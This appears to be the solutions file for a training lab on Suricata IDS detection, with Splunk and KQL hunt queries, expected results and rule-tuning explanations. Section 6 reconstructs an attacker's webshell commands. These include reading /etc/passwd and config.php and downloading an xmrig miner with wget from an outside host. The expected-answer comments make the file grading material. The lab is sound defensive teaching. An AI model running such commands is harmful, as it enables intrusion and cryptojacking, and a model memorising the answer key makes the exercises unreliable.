# Solutions · 06 Suricata IDS

Splunk time picker **All time**. Times are UTC on the scenario day.

## 1. What is in EVE?
```spl
index=suricata | stats count by event_type | sort - count
```
<!-- expect: alert; 950; fileinfo; http -->

dns ~2,380, fileinfo ~2,150, http 1,280, **alert 950**, ssh 439. (The lab drops `flow` and `stats` events
before loading them into the SIEMs.) On disk: `data/out/network/suricata/eve.json` (everything, one JSON per
line) and `fast.log` (one human-readable line per alert). From PowerShell:
```powershell
Select-String -Path data\out\network\suricata\eve.json -Pattern '"event_type":"alert"' | Measure-Object
Get-Content data\out\network\suricata\fast.log -TotalCount 5
```

## 2. Lab rules vs ET Open
```spl
`suricata_alerts`
| eval ruleset=if('alert.signature_id'>=9000000, "lab", "ET Open / built-in")
| stats count dc(alert.signature_id) AS signatures by ruleset
```
<!-- expect: lab; 896; ET Open -->

```spl
`suricata_alerts` alert.signature_id<9000000
| stats count by alert.signature_id alert.signature alert.category alert.severity
| sort - count
```
<!-- expect: ET SCAN LibSSH Based Frequent SSH Connections; ET INFO User-Agent (python-requests) Inbound to Webserver; ET SCAN Nikto Web App Scan in Progress -->

```kql
Suricata_CL
| where event_type == "alert"
| summarize Alerts = count(), Signatures = dcount(alert_signature_id)
    by Ruleset = iff(alert_signature_id >= 9000000, "lab", "ET Open / built-in")
```
<!-- expect: lab; 896; 54 -->

896 alerts from all 9 lab signatures; 54 alerts from 15 ET Open signatures. The ET hits include `ET SCAN LibSSH
Based Frequent SSH Connections Likely BruteForce Attack`, `ET SCAN Potential SSH Scan`, `ET SCAN Nikto Web App
Scan in Progress`, `ET INFO User-Agent (python-requests) Inbound to Webserver`, `ET INFO Packed Executable
Download`, `ET INFO PE EXE or DLL Windows file download HTTP`, `ET HUNTING Generic Powershell DownloadFile
Command`, `ET HUNTING Suspicious Chmod Usage in URI (Inbound)` and `GPL WEB_SERVER 403 Forbidden`.

- Verdict-like: the `SCAN` brute-force / Nikto rules (they describe the activity directly).
- Context: `INFO` and `HUNTING` (a PE download or python-requests is normal for many businesses; they become
  meaningful next to other evidence - e.g. the PowerShell `DownloadFile` hit inside the stager script).
Notice that ET Open found pieces of all three web/SSH/endpoint stories without knowing anything about this
company - and missed the C2 completely, which only the custom rule caught.

## 3. Read a signature
```
alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB QuillBeacon C2 check-in ...";
  flow:established,to_server; http.method; content:"POST"; http.uri; content:"/api/v2/telemetry"; startswith;
  http.user_agent; content:"MSIE 8.0"; classtype:trojan-activity; sid:9000001; rev:1;
  metadata:mitre_technique_id T1071.001, mitre_tactic_name Command_And_Control;)
```
- `alert http` - act on parsed HTTP; `$HOME_NET any -> $EXTERNAL_NET any` - from inside to the internet.
- `flow:established,to_server` - only on established TCP sessions, client-to-server direction.
- `http.method; content:"POST"` - the method buffer must contain POST.
- `http.uri; content:"/api/v2/telemetry"; startswith` - URI must begin with the C2 path.
- `http.user_agent; content:"MSIE 8.0"` - the hard-coded IE 8 user agent.
- `classtype:trojan-activity` - category, which sets severity 1; `sid`/`rev` - identity and version;
  `metadata` - ATT&CK mapping used by the lab's coverage map.

URI alone would hit any legitimate app with an `/api/v2/telemetry` endpoint (many SaaS products have one).
The user agent alone would hit an old kiosk or scanner. Requiring both makes it precise.

## 4. Alert fatigue
```spl
`suricata_alerts` alert.signature_id=9000001
| stats count min(_time) AS first max(_time) AS last by src_ip dest_ip
| eval first=strftime(first, "%H:%M:%S"), last=strftime(last, "%H:%M:%S")
```
<!-- expect: 10.10.20.57; 203.0.113.66; 865 -->

865 alerts, 10.10.20.57 -> 203.0.113.66, 09:32:05 to 23:58:13 - one per beacon. Tuned:
```
alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB QuillBeacon C2 check-in (POST /api/v2/telemetry, legacy MSIE UA)";
  flow:established,to_server; http.method; content:"POST"; http.uri; content:"/api/v2/telemetry"; startswith;
  http.user_agent; content:"MSIE 8.0"; threshold:type limit, track by_src, count 1, seconds 3600;
  classtype:trojan-activity; sid:9000001; rev:2; metadata:mitre_technique_id T1071.001, mitre_tactic_name Command_And_Control;)
```
(Bump `rev` when you change a rule.) You lose the per-beacon timing in the alert stream - you can no longer
measure the beacon from alerts alone - but Zeek's `conn.log` and Suricata's `http` events still have every
request. Alerts are for people; protocol logs are for investigation.

## 5. One connection, two alerts
```spl
`suricata_alerts` (alert.signature_id=9000002 OR alert.signature_id=9000003)
| table _time src_ip src_port dest_ip dest_port alert.signature flow_id app_proto
```
<!-- expect: LAB Script or binary fetched over HTTP without User-Agent; LAB Windows PE executable downloaded over HTTP; 51561 -->

```kql
Suricata_CL
| where event_type == "alert" and alert_signature_id == 9000003
| project TimeGenerated, src_ip, dest_ip, http_hostname, http_url, alert_signature
```
<!-- expect: /dl/msteamsupd.exe; files.dropzone-share.test -->

Two 9000002 alerts (`/a.ps1` at 09:31:43, `/dl/msteamsupd.exe` at 09:31:46) and one 9000003. The 09:31:46
pair shares the same **`flow_id`** (and the same ports 51561 <-> 80): one TCP connection - 9000002 matched
the request (no `User-Agent` header, `.exe` URI), 9000003 matched the response body (`MZ` + "This program
cannot be run in DOS mode"). The server sent the executable **gzip-compressed**, yet 9000003 matched:
`file.data` inspects the body *after* HTTP decompression, so compression does not hide a PE from Suricata.

## 6. The web server under attack
```spl
`suricata_alerts` dest_ip="10.10.30.5" | stats count by alert.signature src_ip | sort - count
```
<!-- expect: 198.51.100.23; LAB Webshell command passed in c= parameter; 198.51.100.200 -->

```spl
index=suricata event_type=http src_ip="198.51.100.23"
| table _time http.http_method http.url http.status http.http_user_agent
| sort _time
```
<!-- expect: /uploads/img.php?c=id; python-requests/2.31.0; xmrig -->

Two attackers: **198.51.100.200** ran Nikto (01:10, ET SCAN Nikto + the lab's 9000007), and **198.51.100.23**
brute-forced SSH at ~02:00 (ET SCAN LibSSH, 9000008), then from 02:15 used `python-requests` against
`/uploads/img.php`:
`id` -> `uname -a` -> `cat /etc/passwd` -> `ls -la /var/www/html` -> `cat /var/www/html/config.php` ->
`ps aux` -> `netstat -antp` -> `wget -q http://203.0.113.80/xmrig -O /tmp/.x` -> `chmod +x /tmp/.x` ->
`crontab -l`. Recon, credential hunting (`config.php` usually holds the database password), then downloading
a cryptominer (`xmrig`) and preparing persistence via cron. Note `203.0.113.80` again: the same server that
hosted the Windows stager. Two incidents, one shared piece of infrastructure.

## 7. High-value assets in KQL
```kql
let hva = _GetWatchlist('HighValueAssets') | project IPAddress, Hostname, Criticality;
Suricata_CL
| where event_type == "alert"
| join kind=inner hva on $left.dest_ip == $right.IPAddress
| summarize Alerts = count(), Signatures = make_set(alert_signature) by Hostname, Criticality, src_ip
| order by Alerts desc
```
<!-- expect: WEB-01; 198.51.100.23; 198.51.100.200 -->

Only **WEB-01** (high) is a destination of alerts: 198.51.100.23 (51 alerts: SSH brute force, webshell,
python-requests, chmod), 198.51.100.200 (Nikto) and a few internet SSH scanners (`SSH-2.0-Go`, 1-2 alerts
each). The internal servers (DC01, SRV-FILE-01) never appear as *destinations* - their attacks came from
inside (lateral movement over SMB) or went out (DNS tunnel), which the perimeter-style rules do not cover.

## 8. The rule that never fired
```powershell
git log -p -- detections/suricata/lab.rules
```
The first version was
`alert http ... (flow:established,to_server; http.method; content:"POST"; stream_size:client,>,1000000; ...)`.
Suricata evaluates `http` rules when it has parsed the request line and headers - at that moment the client has
sent a few hundred bytes, so `stream_size > 1000000` is false, and the rule is never evaluated again for that
request. The fixed version is a `tcp` rule with `flow:established,to_server; stream_size:client,>,1000000;` -
`tcp` rules are evaluated on every packet, so the moment the client side passes 1 MB it matches. The lab's
network test (`tests/test_network.py::test_every_lab_suricata_rule_fires`) caught this: without a test, a
rule that never fires looks exactly like a rule with nothing to find.

After `.\lab network --no-rita`:
```powershell
Select-String -Path data\out\network\suricata\eve.json -Pattern '"signature_id":9000009' |
  ForEach-Object { $_.Line | ConvertFrom-Json } |
  Select-Object timestamp, src_ip, dest_ip, dest_port, @{n='sig';e={$_.alert.signature}}
```
One alert: **10.10.20.57 -> 203.0.113.66:80** at 10:16:31 - the 3.2 MB LSASS-dump upload. The lab's loaded
data already includes it (after you change a rule, reload with `.\lab load splunk --force` / `.\lab load kusto`):
```spl
`suricata_alerts` alert.signature_id=9000009 | table _time src_ip dest_ip dest_port alert.signature
```
<!-- expect: 10.10.20.57; 203.0.113.66; Large upload -->

## 9. Write your own rule
```
alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB Legacy MSIE 8.0 user agent to the internet";
  flow:established,to_server; http.user_agent; content:"MSIE 8.0"; threshold:type limit, track by_src, count 1, seconds 3600;
  classtype:bad-unknown; sid:9000020; rev:1; metadata:mitre_technique_id T1071.001, mitre_tactic_name Command_And_Control;)
```
Put it on **one line** in `detections/suricata/lab.rules`, then:
```powershell
.\lab network --no-rita
(Select-String -Path data\out\network\suricata\eve.json -Pattern '"signature_id":9000020').Count
```
Expect **about 15**: the first alert at ~09:32 from 10.10.20.57, then one more each time a new 3600-second
window opens (~10:32, ~11:32, ... ~23:32). `threshold: type limit` counts from the first alert of each window,
not from wall-clock hours. Because every lab rule must fire, `tests/test_network.py` will now also require
SID 9000020 to fire. If you get 0, check the rule loaded:
`Select-String data\out\network\suricata\suricata.log -Pattern "error"`.

## 10. Think like a rule reviewer
- **9000005 (non-corporate resolver).** False positives: a laptop on a home or hotel network before the VPN
  connects, a developer's VM using 8.8.8.8, an appliance with a hard-coded resolver. Evasion: DNS over HTTPS
  (port 443) or tunnelling through the corporate resolver (DC01 would forward the queries - slower, but this
  rule would stay silent).
- **9000008 (30+ SSH SYNs in 60 s).** False positives: a monitoring system or Ansible run opening many SSH
  sessions; a NAT gateway hiding many users. Evasion: go slow (one guess every few seconds) or spread guesses
  across many source IPs.
- The internet scanners made only 2-7 attempts each over minutes - far below 30 in 60 seconds. That is the
  intended trade-off: background noise stays quiet; a determined brute force (412 connections in ~6 minutes)
  stands out.
